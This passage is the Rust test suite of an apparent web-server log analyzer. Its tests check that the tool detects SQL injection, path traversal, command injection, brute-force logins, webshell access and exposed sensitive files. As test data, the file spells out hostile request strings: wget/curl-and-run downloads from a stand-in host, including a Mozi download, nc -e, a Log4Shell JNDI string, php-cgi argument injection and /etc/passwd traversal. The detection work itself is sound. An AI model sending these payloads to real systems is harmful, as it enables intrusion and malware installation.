        let php = r#"203.0.113.50 - - [07/Dec/2026:10:00:00 +0000] "GET /<?php echo 1;?> HTTP/1.1" 404 10 "-" "x""#;
        for (r, k) in [
            (line(&target, 404), "command"),
            (parse_line(php).unwrap(), "code"),
            (line("/cgi-bin/diag.cgi?1.1.1.1&python3.8%20-c%20x", 404), "command"),
            (line("/cgi-bin/diag.cgi?1.1.1.1&nc.traditional%20-e%20x", 404), "command"),
            (line("/?q=<svg&onload=confirm(1)>", 404), "xss"),
        ] {
            assert_eq!(attack_pattern_0912(&r), Some(k), "0.9.12 reference: {}?{}", r.path, r.query);
            assert_eq!(attack_pattern(&r), Some(k), "{}?{}", r.path, r.query);
        }
        for t in ["/?a=1&id.x=12&id.y=7", "/?x=1&cat.id=5", "/?x=1&id-token=5&sh.v=2"] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
    }

    #[test]
    fn form_decoding() {
        assert_eq!(form_decode("a+b%2Bc"), "a b+c");
        assert_eq!(url_decode("a+b"), "a+b");
        let (plain, form) = query_parts("a=1+2&&b=%26&c");
        assert_eq!(plain, vec!["a=1+2", "b=&", "c"]);
        assert_eq!(form, vec!["a=1 2"]);
    }

    #[test]
    fn attack_attempt_sends_statistics_early_with_marker() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.probes_since = Instant::now() - Duration::from_secs(20);
        let r = parse_line(r#"203.0.113.5 - - [05/Dec/2026:10:00:00 +0100] "GET /?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 10 "-" "x""#).unwrap();
        assert!(a.feed(&r, "l").is_empty());
        let Some(Out::Detect(d)) = a.flush(false).into_iter().next() else { panic!("no early statistics") };
        assert_eq!(d.rule, "web_probes");
        assert!(d.detail.contains("[attack:sqli] /?id="), "{}", d.detail);
        // next one only after PROBES_EARLY
        assert!(a.feed(&r, "l").is_empty());
        assert!(a.flush(false).is_empty());
        // 50 ordinary probes of one IP → urgent as well
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.probes_since = Instant::now() - Duration::from_secs(20);
        let p = parse_line(r#"198.51.100.4 - - [05/Dec/2026:10:00:00 +0100] "GET /phpmyadmin/ HTTP/1.1" 404 10 "-" "x""#).unwrap();
        for _ in 0..49 {
            b.feed(&p, "l");
        }
        assert!(b.flush(false).is_empty());
        b.feed(&p, "l");
        assert_eq!(b.flush(false).len(), 1);
    }

    /// B8 (0.9.15): unambiguous attack attempts are marked and sent at once; generic matches and the known false hit stay
    /// unmarked
    #[test]
    fn unambiguous_attacks_are_marked() {
        let req = |target: &str, ua: &str| {
            parse_line(&format!(r#"203.0.113.5 - - [08/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" 200 10 "-" "{ua}""#)).unwrap()
        };
        let sure = |target: &str, ua: &str| {
            let r = req(target, ua);
            attack_pattern(&r).is_some_and(|k| unambiguous_attack(&r, k))
        };
        for t in [
            "/?id=1%20UNION%20SELECT%201,2,3--",
            "/index.php?id=1+union+all+select+null,version()",
            "/x.php?id=1%20AND%20extractvalue(1,concat(0x7e,version()))",
            "/shop?cat=1'%20AND%20SLEEP(5)--%20-",
            "/cgi-bin/luci?x=;cd%20/tmp;wget%20http://198.51.100.9/x.sh;chmod%20777%20x.sh;sh%20x.sh",
            "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://198.51.100.9:8080/Mozi.m+-O+/tmp/netgear;sh+netgear",
            "/?q=$(curl%20-s%20http://198.51.100.9/a|sh)",
            "/?x=a;cat${IFS}/etc/hostname",
            "/?file=../../../../etc/passwd",
            "/index.php?page=/proc/self/environ",
            "/php-cgi/php-cgi.exe?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
        ] {
            assert!(sure(t, "Mozilla/5.0"), "{t}");
        }
        assert!(sure("/", "${jndi:ldap://198.51.100.9/a}"), "Log4Shell in the user agent");
        for (t, ua) in [
            ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "Mozilla/5.0"),
            ("/?id=1%20AND%201=1--%20", "Mozilla/5.0"),
            ("/?cmd=;id", "Mozilla/5.0"),
            ("/?x=../../config.php", "Mozilla/5.0"),
            ("/", "sqlmap/1.7"),
            ("/api/automationen/board?status=1&ids[]=4824&ids[]=4825&view=list", "Mozilla/5.0"),
            ("/api/automationen/board?ids%5B%5D=4824&id=5", "Mozilla/5.0"),
            ("/blog?s=how+to+use+wget+and+curl", "Mozilla/5.0"),
        ] {
            assert!(!sure(t, ua), "{t} {ua}");
        }
        // marked in the statistics with status and size (B7), sent without waiting for PROBES_EARLY
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.probes_since = Instant::now() - Duration::from_secs(3);
        let mut r = req("/?file=../../../../etc/passwd", "x");
        r.size = 2048;
        assert!(a.feed(&r, "l").is_empty());
        let Some(Out::Detect(d)) = a.flush(false).into_iter().next() else { panic!("not sent at once") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let ip = &v["ips"][0];
        assert_eq!(ip["sure"].as_u64(), Some(1));
        let p = &ip["paths"][0];
        assert!(p[0].as_str().unwrap().starts_with("[attack:traversal] "));
        assert_eq!(p[1].as_u64(), Some(1));
        assert_eq!(p[2], serde_json::json!({ "st": { "200": 1 }, "b": [2048, 2048], "sure": true }));
        // a generic attack match waits for PROBES_EARLY and carries no marker
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.probes_since = Instant::now() - Duration::from_secs(3);
        b.feed(&req("/?cmd=;id", "x"), "l");
        assert!(b.flush(false).is_empty());
        let Some(Out::Detect(d)) = b.flush(true).into_iter().next() else { panic!() };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert!(v["ips"][0].get("sure").is_none() && v["ips"][0]["paths"][0][2].get("sure").is_none());
        assert_eq!(v["ips"][0]["paths"][0][2]["st"], serde_json::json!({ "200": 1 }));
    }

    #[test]
    fn installer_path_table() {
        for (p, want) in [
            ("/core/install.php", true),
            ("/sub/core/install.php?rewrite=ok", true),
            ("/install.php", true),
            ("/CORE/Install.php", true),
            ("/wp-admin/install.php", false),
            ("/administrator/install.php", false),
            ("/installation/install.php", false),
            ("/phpmyadmin/install.php", false),
            ("/core/install.phpx", false),
            ("/index.php", false),
        ] {
            assert_eq!(installer_path(p), want, "{p}");
        }
    }

    #[test]
    fn installer_call_is_reported_among_many_scanner_paths() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let line = |m: &str, p: &str, st: u16| format!(r#"198.51.100.9 - - [23/Nov/2026:07:17:00 +0100] "{m} {p} HTTP/1.1" {st} 400 "-" "x""#);
        for i in 0..25 {
            let r = parse_line(&line("GET", &format!("/phpmyadmin{i}/index.php"), 404)).unwrap();
            a.feed(&r, "l");
        }
        let r = parse_line(&line("GET", "/core/install.php?rewrite=ok", 200)).unwrap();
        assert!(a.feed(&r, "l").is_empty());
        assert!(a.probes_urgent, "reported soon");
        assert!(!a.probes_sure, "no web-scanner measure");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let paths = v["ips"][0]["paths"].as_array().unwrap();
        assert_eq!(paths.len(), 8);
        assert_eq!(paths[0][0].as_str(), Some("/core/install.php"));
        assert_eq!(paths[0][2]["st"], serde_json::json!({ "200": 1 }));
        assert_eq!(paths[0][2]["inst"], serde_json::json!(true));
        assert!(paths[0][2].get("sure").is_none());
        // an installer answered with 403 (finished site) is not reported through this way
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.feed(&parse_line(&line("GET", "/core/install.php", 403)).unwrap(), "l");
        assert!(b.flush(true).is_empty());
    }

    #[test]
    fn redirected_scanner_paths_count_as_probes() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for (p, st) in [("/.env", 301), ("/phpmyadmin/index.php", 302), ("/wp-config.php.save", 302), ("/about-us", 301)] {
            let r = parse_line(&format!(r#"198.51.100.9 - - [23/Nov/2026:07:17:00 +0100] "GET {p} HTTP/1.1" {st} 400 "-" "x""#)).unwrap();
            assert!(a.feed(&r, "l").is_empty(), "{p}");
        }
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!(v["ips"][0]["n"].as_u64(), Some(3), "three scanner paths, the normal page does not count");
    }

    #[test]
    fn roots_from_config() {
        let c = "server {\n  server_name shop.example www.shop.example _;\n  root /var/www/shop/public;\n  location / { root $doc; }\n}\n\
                 <VirtualHost *:80>\n  ServerName blog.example:80\n  DocumentRoot \"/srv/blog/\"\n</VirtualHost>\nserver {\n  root /var/www/html;\n}";
        assert_eq!(parse_roots(c), vec!["/var/www/shop/public", "/srv/blog", "/var/www/html"]);
        assert_eq!(
            parse_sites(c),
            vec![
                ("/var/www/shop/public".to_string(), "shop.example, www.shop.example".to_string()),
                ("/srv/blog".to_string(), "blog.example".to_string()),
                ("/var/www/html".to_string(), String::new()),
            ]
        );
    }

    #[test]
    fn sensitive_files() {
        for p in ["/.env", "/.git/config", "/backup.sql.gz", "/wp-config.php.bak", "/wp-config.php~", "/app/etc/env.php.old", "/phpinfo.php", "/server-status"] {
            assert!(sensitive(p).is_some(), "{p}");
        }
        for p in ["/index.php", "/wp-config.php", "/environment.html", "/blog/.envelope", "/test.php"] {
            assert!(sensitive(p).is_none(), "{p}");
        }
    }

    #[test]
    fn env_and_config_copies_are_sensitive() {
        for p in ["/env.txt", "/env-sicherung.txt", "/env_backup", "/.env.local", "/env.production", "/sites/default/settings.php.bak", "/typo3conf/LocalConfiguration.php.bak",
            "/config/LocalConfiguration.php~", "/sites/default/settings.local.php.old"] {
            assert!(sensitive(p).is_some(), "{p}");
        }
        for p in ["/env.js", "/env-config.js", "/env.json", "/env.php", "/environment.txt", "/envelope.txt", "/env", "/assets/env.css", "/sites/default/settings.php"] {
            assert!(sensitive(p).is_none(), "{p}");
        }
    }
    #[test]
    fn exposed_tools_are_reported_when_they_answer() {
        for p in ["/_ignition/health-check", "/_ignition/execute-solution", "/_debugbar/open", "/_profiler/latest", "/app_dev.php/login", "/telescope/requests", "/horizon", "/typo3/install.php", "/index.php/_ignition/health-check"] {
            assert!(exposed_tool(p).is_some(), "{p}");
        }
        for p in ["/", "/blog/ignition-switch", "/horizons-of-tech", "/telescopes.html", "/typo3/index.php", "/wp-login.php", "/profiler-tips", "/app_development.php"] {
            assert!(exposed_tool(p).is_none(), "{p}");
        }
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let ok = a.feed(&bf_line("GET", "/_ignition/health-check", 200, 120, "198.51.100.7"), "l");
        assert!(matches!(ok.as_slice(), [Out::Detect(d)] if d.rule == "web_sensitive_file_served" && d.severity == "high" && d.detail.contains("Ignition")), "{}", ok.len());
        assert!(a.feed(&bf_line("GET", "/_ignition/health-check", 200, 120, "198.51.100.8"), "l").is_empty(), "once an hour per site and tool");
        assert!(a.feed(&bf_line("GET", "/_debugbar/open", 404, 120, "198.51.100.7"), "l").is_empty(), "refused/not there: nothing");
        assert!(a.feed(&bf_line("GET", "/telescope", 403, 120, "198.51.100.7"), "l").is_empty());
    }


    #[test]
    fn nikto_404_probe_is_a_tool_even_with_forged_agent() {
        let r = bf_line("PUT", "/nikto-test-jMRvB2MA.html", 404, 48233, "198.51.100.7");
        assert_eq!(attack_pattern(&r), Some("tool"));
        assert_eq!(attack_pattern_0912(&r), Some("tool"));
        assert_eq!(attack_pattern(&bf_line("GET", "/blog/nikon-test.html", 404, 100, "198.51.100.7")), None);
    }

    #[test]
    fn attack_mark_is_not_buried_by_scanner_paths() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..40 {
            a.feed(&bf_line("GET", &format!("/backup{i}.sql"), 404, 100, "198.51.100.9"), "l");
        }
        a.feed(&bf_line("PUT", "/nikto-test-AbCd1234.html", 404, 100, "198.51.100.9"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert!(v["ips"][0]["paths"].as_array().unwrap().iter().any(|p| p[0].as_str().unwrap().starts_with("[attack:tool] /nikto-test-")), "{v}");
    }

    /// The hash order of the path table is random per instance: repeat with many instances, the mark must always be there
    /// (before: equal counts, the mark was among the 8 sent only by chance)
    #[test]
    fn attack_mark_is_sent_for_every_hash_order() {
        for _ in 0..300 {
            let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
            for i in 0..40 {
                a.feed(&bf_line("GET", &format!("/backup{i}.sql"), 404, 100, "198.51.100.9"), "l");
            }
            a.feed(&bf_line("PUT", "/nikto-test-AbCd1234.html", 404, 100, "198.51.100.9"), "l");
            let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
            let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
            let paths = v["ips"][0]["paths"].as_array().unwrap();
            assert_eq!(paths.len(), 8);
            assert!(paths[0][0].as_str().unwrap().starts_with("[attack:tool] /nikto-test-"), "{v}");
        }
    }

    /// m1_att: the statistics carry the number of ALL attack requests of an IP (the 20 remembered / 8 sent paths no longer limit the count);
    /// no field without an attack (output of existing tests unchanged), one request = one count
    #[test]
    fn attack_requests_are_counted_beyond_the_path_limits() {
        // pentest-like load: 40 different attack paths x 25 requests, plus scanner paths without a pattern
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for round in 0..25 {
            for i in 0..40 {
                a.feed(&bf_line("GET", &format!("/?file=../../../../etc/passwd&x={i}"), 200, 2048, "198.51.100.9"), "l");
            }
            a.feed(&bf_line("GET", &format!("/backup{round}.sql"), 404, 100, "198.51.100.9"), "l");
        }
        a.feed(&bf_line("GET", "/backup.sql", 404, 100, "198.51.100.10"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let ips = v["ips"].as_array().unwrap();
        let attacker = ips.iter().find(|i| i["ip"] == "198.51.100.9").unwrap();
        assert_eq!(attacker["att"].as_u64(), Some(1000));
        assert!(attacker["paths"].as_array().unwrap().len() <= 8);
        let marks: u64 = attacker["paths"].as_array().unwrap().iter().filter(|p| p[0].as_str().unwrap().starts_with("[attack:")).map(|p| p[1].as_u64().unwrap()).sum();
        assert!(marks < 1000, "the sent marks alone undercount ({marks})");
        // an IP that only probes has no field
        let scanner = ips.iter().find(|i| i["ip"] == "198.51.100.10").unwrap();
        assert!(scanner.get("att").is_none());
        // the window starts anew
        a.feed(&bf_line("GET", "/?file=../../../../etc/passwd", 200, 10, "198.51.100.9"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!() };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!(v["ips"][0]["att"].as_u64(), Some(1));
    }

    fn bf_line(m: &str, p: &str, st: u16, size: u64, ip: &str) -> Req {
        parse_line(&format!(r#"{ip} - - [10/Dec/2026:12:00:00 +0100] "{m} {p} HTTP/1.1" {st} {size} "-" "Mozilla/5.0""#)).unwrap()
    }

    #[test]
    fn login_attempt_table() {
        let r = |m: &str, p: &str, st: u16| bf_line(m, p, st, 500, "198.51.100.7");
        for (m, p, st, want) in [
            ("POST", "/wp-login.php", 200, true), ("POST", "/blog/wp-login.php", 302, true), ("POST", "/xmlrpc.php", 200, true), ("POST", "/api/oauth/token", 400, true),
            ("POST", "/login", 302, true), ("POST", "/index.php/login", 200, true), ("POST", "/user/login", 200, true), ("POST", "/typo3/login", 200, true),
            ("POST", "/administrator/index.php", 303, true), ("POST", "/administrator/", 200, true), ("POST", "/admin", 302, true), ("POST", "/admin/admin/index/index/", 200, true), ("GET", "/admin/admin/index/index/", 200, false),
            ("POST", "/rest/V1/integration/admin/token", 401, true), ("POST", "/account/login", 200, true), ("GET", "/remote.php/dav/", 401, true),
            ("PROPFIND", "/remote.php/webdav/", 401, true), ("GET", "/remote.php/dav/files/x/", 429, true), ("GET", "/remote.php/dav/", 403, false),
            ("GET", "/wp-login.php", 200, false), ("GET", "/login", 200, false), ("POST", "/wp-login.php", 404, false), ("POST", "/login", 404, false),
            ("GET", "/remote.php/dav/", 200, false), ("POST", "/wp-login.php?action=lostpassword", 200, false),
            ("POST", "/administrator/index.php?option=com_content&layout=edit&id=5", 303, false), ("POST", "/contact", 200, false), ("POST", "/blog/login-help", 200, false),
        ] {
            assert_eq!(login_attempt(&r(m, p, st)).is_some(), want, "{m} {p} {st}");
        }
        // a multicall answer (one fault per password) is a series by itself, a small answer is one attempt
        assert_eq!(login_attempt(&bf_line("POST", "/xmlrpc.php", 200, 12_000, "198.51.100.7")), Some(BF_MIN));
        assert_eq!(login_attempt(&bf_line("POST", "/xmlrpc.php", 200, 600, "198.51.100.7")), Some(1));
    }

    fn bf_marks(a: &mut Analyzer) -> Vec<(String, u64)> {
        let mut out = Vec::new();
        for o in a.flush(true) {
            if let Out::Detect(d) = o {
                let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
                for ip in v["ips"].as_array().unwrap() {
                    for p in ip["paths"].as_array().unwrap() {
                        if let Some(rest) = p[0].as_str().unwrap().strip_prefix("[attack:bruteforce] ") {
                            out.push((format!("{}|{rest}", ip["ip"].as_str().unwrap()), p[1].as_u64().unwrap()));
                        }
                    }
                }
            }
        }
        out
    }

    #[test]
    fn login_bruteforce_is_marked_once_per_ip() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for _ in 0..(BF_MIN - 1) {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(bf_marks(&mut a).is_empty(), "below the threshold");
        for _ in 0..40 {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(a.probes_urgent && !a.probes_sure, "reported soon, no web-scanner measure");
        let m = bf_marks(&mut a);
        assert_eq!(m, vec![("198.51.100.7|/user/login".to_string(), u64::from(BF_MIN))], "once, not for every request after it");
        for _ in 0..40 {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(bf_marks(&mut a).is_empty(), "the IP is quiet for an hour");
        // other IPs are counted on their own; page views and a normal user logging in twice are no series
        for _ in 0..30 {
            a.feed(&bf_line("GET", "/user/login", 200, 5000, "198.51.100.8"), "l");
        }
        for _ in 0..3 {
            a.feed(&bf_line("POST", "/user/login", 303, 0, "198.51.100.9"), "l");
        }
        assert!(bf_marks(&mut a).is_empty());
        // a single multicall request
        a.feed(&bf_line("POST", "/xmlrpc.php", 200, 15_000, "198.51.100.10"), "l");
        assert_eq!(bf_marks(&mut a).len(), 1);
    }

    #[test]
    fn login_bruteforce_memory_is_bounded() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..(BF_MAX_IPS + 500) {
            a.feed(&bf_line("POST", "/login", 302, 0, &format!("203.0.{}.{}", i / 250, i % 250)), "l");
        }
        assert!(a.bf.len() <= BF_MAX_IPS);
    }

    #[test]
    fn webshell_access_and_dedupe() {
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/blog/wp-content/uploads/2026/11/x.php", "php-fpm8.2");
        recent.note("/var/www/blog/readme.txt", "vim"); // not a PHP file
        let mut a = Analyzer::new(recent.clone());
        let r = parse_line(COMBINED).unwrap();
        let out = a.feed(&r, "nginx/access.log");
        let d: Vec<_> = out.iter().filter_map(|o| if let Out::Detect(d) = o { Some(d) } else { None }).collect();
        assert_eq!(d.len(), 1);
        assert_eq!((d[0].rule.as_str(), d[0].severity.as_str()), ("web_new_php_accessed", "critical")); // by the web server
        assert!(d[0].detail.contains("/var/www/blog/wp-content/uploads/2026/11/x.php"));
        assert!(a.feed(&r, "nginx/access.log").is_empty()); // same IP + file: once per hour
        // 404 on the same file: nothing
        let mut r404 = r.clone();
        r404.status = 404;
        r404.ip = "198.51.100.2".into();
        assert!(a.feed(&r404, "x").is_empty());
    }

    #[test]
    fn status_pages_only_with_module_and_not_fallback() {
        let root = std::env::temp_dir().join(format!("si-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let line = |p: &str, sz: u32| parse_line(&format!(r#"91.92.93.30 - - [16/Nov/2026:14:52:38 +0100] "GET {p} HTTP/1.1" 200 {sz} "-" "x""#)).unwrap();
        // Real case: mod_info not loaded, app behind a proxy serves its page everywhere
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.roots = vec![root.to_string_lossy().into_owned()];
        a.handlers = (true, false);
        assert!(a.feed(&line("/server-info", 2779), "l").is_empty());
        // mod_status loaded, but the response is as large as the fallback page before (/sendgrid.env)
        assert!(a.feed(&line("/sendgrid.env", 2776), "l").is_empty());
        assert!(a.feed(&line("/server-status", 2779), "l").is_empty());
        // real status page: module loaded, different size → alarm
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.roots = a.roots.clone();
        b.handlers = (true, true);
        assert!(matches!(&b.feed(&line("/server-status", 9120), "l")[..], [Out::Detect(d)] if d.severity == "high"));
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn post_to_upload_and_sensitive() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let p = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "POST /images/cache/a.php HTTP/1.1" 200 33 "-" "x""#).unwrap();
        assert!(matches!(&a.feed(&p, "l")[..], [Out::Detect(d)] if d.rule == "web_post_php_upload_dir"));
        let e = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.env HTTP/1.1" 200 900 "-" "x""#).unwrap();
        // webroot unknown: report, but only "medium"
        assert!(matches!(&a.feed(&e, "l")[..], [Out::Detect(d)] if d.rule == "web_sensitive_file_served" && d.severity == "medium"));
        // webroot known: only if the file exists, then with path
        let root = std::env::temp_dir().join(format!("wr-{}", std::process::id()));
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git/config"), "[core]").unwrap();
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.roots = vec![root.to_string_lossy().into_owned()];
        assert!(b.feed(&e, "l").is_empty()); // .env does not exist → home page as fallback, no alarm
        let g = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.git/config HTTP/1.1" 200 6 "-" "x""#).unwrap();
        let out = b.feed(&g, "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.severity == "high" && d.detail.contains("/.git/config (6 bytes)")));
        // domain from the configuration + directory in the evidence
        let mut c = Analyzer::new(Arc::new(RecentPhp::default()));
        c.set_sites(vec![(root.to_string_lossy().into_owned(), "shop.example".into())]);
        let out = c.feed(&g, "nginx/access.log");
        let Out::Detect(d) = &out[0] else { panic!() };
        assert!(d.detail.contains("Website: shop.example (according to the web server configuration)\n"), "{}", d.detail);
        assert!(d.detail.contains(&format!("Directory: {}/.git\n", root.to_string_lossy())), "{}", d.detail);
        let t = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /../etc/passwd.sql HTTP/1.1" 200 6 "-" "x""#).unwrap();
        assert!(b.feed(&t, "l").is_empty());
        std::fs::remove_dir_all(&root).ok();
        let e404 = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.git/config HTTP/1.1" 404 900 "-" "x""#).unwrap();
        assert!(a.feed(&e404, "l").is_empty());
    }

    /// 0.9.18: a catch-all answers a dump address with a 124-byte placeholder and 200 – reported only as "info" (once
    /// per website and size, "possible placeholder"), never as a leak; the real transfer, a compressed one and every
    /// larger partial answer (aborted download) stay "high"; the exposure check of tyrosec is never a placeholder
    #[test]
    fn tiny_answer_for_big_dump_is_no_leak() {
        let root = std::env::temp_dir().join(format!("wr-trunc-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("db.sql"), vec![b'x'; 100_000]).unwrap();
        std::fs::File::create(root.join("big.sql")).unwrap().set_len(35_000_000).unwrap(); // sparse
        std::fs::write(root.join("small.sql"), vec![b'x'; 300]).unwrap();
        std::fs::write(root.join(".env"), vec![b'x'; 20_000]).unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git/config"), vec![b'x'; 8_000]).unwrap();
        std::fs::write(root.join("wp-config.php.bak"), vec![b'x'; 20_000]).unwrap();
        std::fs::write(root.join(".htpasswd"), vec![b'x'; 8_000]).unwrap();
        std::fs::write(root.join("backup.zip"), vec![b'x'; 100_000]).unwrap();
        std::fs::write(root.join("db.sql.gz"), vec![b'x'; 100_000]).unwrap();
        let line = |p: &str, size: u64, ua: &str| parse_line(&format!(r#"203.0.113.7 - - [15/Nov/2026:10:00:00 +0100] "GET {p} HTTP/1.1" 200 {size} "-" "{ua}""#)).unwrap();
        let get = |p: &str, size: u64| line(p, size, "x");
        let new = || {
            let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
            a.roots = vec![root.to_string_lossy().into_owned()];
            a
        };
        let sev = |o: &[Out]| match o {
            [Out::Detect(d)] if d.rule == "web_sensitive_file_served" => d.severity.clone(),
            [] => "none".to_string(),
            _ => "other".to_string(),
        };
        let mut a = new();
        // placeholder: info with the amount served, no leak; the same size again is quiet (learned as fallback size)
        let first = a.feed(&get("/db.sql", 124), "l");
        assert_eq!(sev(&first), "info");
        let Out::Detect(d) = &first[0] else { panic!() };
        assert!(d.detail.contains("Possible placeholder") && d.detail.contains("124 of 100000 bytes"), "{}", d.detail);
        assert!(a.feed(&get("/db.sql", 124), "l").is_empty() && a.feed(&get("/db.sql", 150), "l").is_empty(), "same placeholder size: quiet");
        assert_eq!(sev(&new().feed(&get("/db.sql", 999), "l")), "info", "just under 1 KiB and 1 %: placeholder, but visible");
        // the same address with the full file or a compressed transfer (about 10 %) is a leak
        assert_eq!(sev(&a.feed(&get("/db.sql", 100_000), "l")), "high");
        assert_eq!(sev(&new().feed(&get("/db.sql", 10_000), "l")), "high");
        // aborted download of a 35 MB dump after 300 kB / 64 kB / 1 KiB (all below 1 %) stays a hit
        for sent in [300_000, 65_536, 1024] {
            let out = new().feed(&get("/big.sql", sent), "l");
            assert_eq!(sev(&out), "high", "{sent}");
            let Out::Detect(d) = &out[0] else { panic!() };
            assert!(d.detail.contains(&format!("Only {sent} of 35000000 bytes served")), "{}", d.detail);
        }
        // limits: 1023 bytes of a big file is a placeholder, 1 KiB is not; 1 % of the file or more is no placeholder
        assert_eq!(sev(&new().feed(&get("/big.sql", 1023), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/db.sql", 1000), "l")), "high", "1 % of the file is not below 1 %");
        assert_eq!(sev(&new().feed(&get("/db.sql", 1001), "l")), "high");
        // small file (below 4 KiB): size rule does not apply, unchanged behaviour
        assert_eq!(sev(&new().feed(&get("/small.sql", 124), "l")), "high");
        // log line without a size ("-" → 0 bytes): never reaches the rule
        let none = parse_line(r#"203.0.113.7 - - [15/Nov/2026:10:00:00 +0100] "GET /db.sql HTTP/1.1" 200 - "-" "x""#).unwrap();
        assert!(new().feed(&none, "l").is_empty());
        // the exposure check reads only the first bytes: 124 logged bytes of a 20 KB file are still "really reachable"
        let own = new().feed(&line("/.env", 124, "tyrosec-exposure-check/2.0 (+https://tyrosec.com/en/exposure-check/)"), "l");
        assert_eq!(sev(&own), "high");
        let Out::Detect(d) = &own[0] else { panic!() };
        assert!(d.detail.contains("exposure check"), "{}", d.detail);
        // review 2 F9: the placeholder rule is for dump/archive types only – small, highly sensitive files stay a hit even
        // with a few served bytes (the first lines of a `.env` hold credentials), with the amount served in the detail
        for (path, size) in [("/.env", 20_000), ("/.git/config", 8_000), ("/wp-config.php.bak", 20_000), ("/.htpasswd", 8_000)] {
            for sent in [124, 150, 999] {
                let out = new().feed(&get(path, sent), "l");
                assert_eq!(sev(&out), "high", "{path} {sent}");
                if sent * 100 >= size {
                    continue; // 1 % of the file or more: no "partial" note, still a plain hit
                }
                let Out::Detect(d) = &out[0] else { panic!() };
                assert!(d.detail.contains(&format!("Only {sent} of {size} bytes served")), "{path}: {}", d.detail);
            }
        }
        // archives and dumps of other names stay placeholder candidates
        assert_eq!(sev(&new().feed(&get("/backup.zip", 124), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/db.sql.gz", 124), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/backup.zip", 100_000), "l")), "high");
        assert!(placeholder_candidate("/x/db.SQL") && placeholder_candidate("/backup.zip"));
        for p in ["/.env", "/.env.production", "/.git/config", "/wp-config.php.bak", "/config.php.old", "/.htpasswd", "/phpinfo.php", "/env.txt"] {
            assert!(!placeholder_candidate(p), "{p}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn wordpress_logins_aggregate_and_flush_before_success() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let fail = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        // the 10th and 20th attempt go out at once (early send for blocks), the rest stays in the window
        let mut early = Vec::new();
        for _ in 0..30 {
            early.extend(a.feed(&fail, "l").into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l.count) } else { None }));
        }
        assert_eq!(early, vec![10, 10]);
        let ok = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:01:00 +0100] "POST /wp-login.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        assert!(a.feed(&ok, "l").is_empty(), "success only after /wp-admin");
